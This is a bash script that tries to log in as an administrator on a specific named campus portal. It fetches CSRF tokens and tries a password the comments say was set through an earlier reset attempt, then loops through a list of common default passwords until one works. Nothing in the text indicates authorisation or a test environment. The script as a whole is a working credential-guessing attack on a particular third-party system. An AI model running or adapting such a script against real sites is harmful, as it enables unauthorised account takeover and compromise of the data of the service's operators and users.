#!/bin/bash
# Try to login as admin after potential password reset

BASE_URL="https://portal.cloudcampus24.com"
LOGIN_URL="${BASE_URL}/UserAuth/Login"
ADMIN_USER="Admin@dcc"
COOKIE_FILE="/tmp/admin_test_cookies.txt"

GREEN='\033[0;32m'
YELLOW='\033[1;33m'
RED='\033[0;31m'
CYAN='\033[0;36m'
NC='\033[0m'

echo "================================================================================"
printf "${CYAN}Testing Admin Login After Potential Password Reset${NC}\n"
echo "================================================================================"
echo ""

# Function to get CSRF token
get_csrf_token() {
    local page_content=$(curl -s -k --cookie-jar "$COOKIE_FILE" "${LOGIN_URL}")
    local token=$(echo "$page_content" | grep -o '__RequestVerificationToken.*value="[^"]*"' | grep -o 'value="[^"]*"' | cut -d'"' -f2)
    echo "$token"
}

# Function to test login
test_admin_login() {
    local password="$1"
    
    printf "${YELLOW}[*] Testing Admin@dcc with password: $password${NC}\n"
    
    csrf_token=$(get_csrf_token)
    
    response=$(curl -s -i -k -L \
        -X POST \
        -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
        -H "Content-Type: application/x-www-form-urlencoded" \
        -H "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" \
        -H "Referer: ${LOGIN_URL}" \
        -H "Origin: ${BASE_URL}" \
        --cookie-jar "$COOKIE_FILE" \
        --cookie "$COOKIE_FILE" \
        -d "UserName=${ADMIN_USER}&Password=${password}&__RequestVerificationToken=${csrf_token}" \
        "$LOGIN_URL")
    
    # Check for success
    if echo "$response" | grep -qi "Location.*dashboard\|Location.*home\|Location: /[^L]"; then
        printf "${GREEN}[!!!] SUCCESS! Password found: $password${NC}\n"
        echo ""
        echo "$response" | head -30
        return 0
    fi
    
    if echo "$response" | grep -qi "dashboard\|welcome.*user\|logout" | grep -qvi "login"; then
        if ! echo "$response" | grep -qi "invalid\|incorrect\|failed\|error"; then
            printf "${GREEN}[!!!] SUCCESS (content-based)! Password found: $password${NC}\n"
            return 0
        fi
    fi
    
    printf "${RED}[-] Failed${NC}\n\n"
    return 1
}

# Try the password we attempted to set
printf "${CYAN}[*] Testing password we attempted to reset to${NC}\n\n"
test_admin_login "Test12345!"

# Also try other common variations
printf "\n${CYAN}[*] Testing other common admin passwords${NC}\n\n"

passwords=(
    "admin"
    "Admin"
    "admin123"
    "Admin123"
    "Admin@123"
    "Admin@1234"
    "admin@123"
    "password"
    "Password"
    "Password123"
    "P@ssw0rd"
    "cloudcampus"
    "cloudcampus24"
    "dcc"
    "dcc123"
    "DCC@123"
    "Dcc@123"
)

for pwd in "${passwords[@]}"; do
    if test_admin_login "$pwd"; then
        printf "\n${GREEN}[!!!] ADMIN PASSWORD FOUND: $pwd${NC}\n"
        break
    fi
    sleep 1
done

rm -f "$COOKIE_FILE"

echo ""
echo "================================================================================"
printf "${CYAN}Testing Complete${NC}\n"
echo "================================================================================"
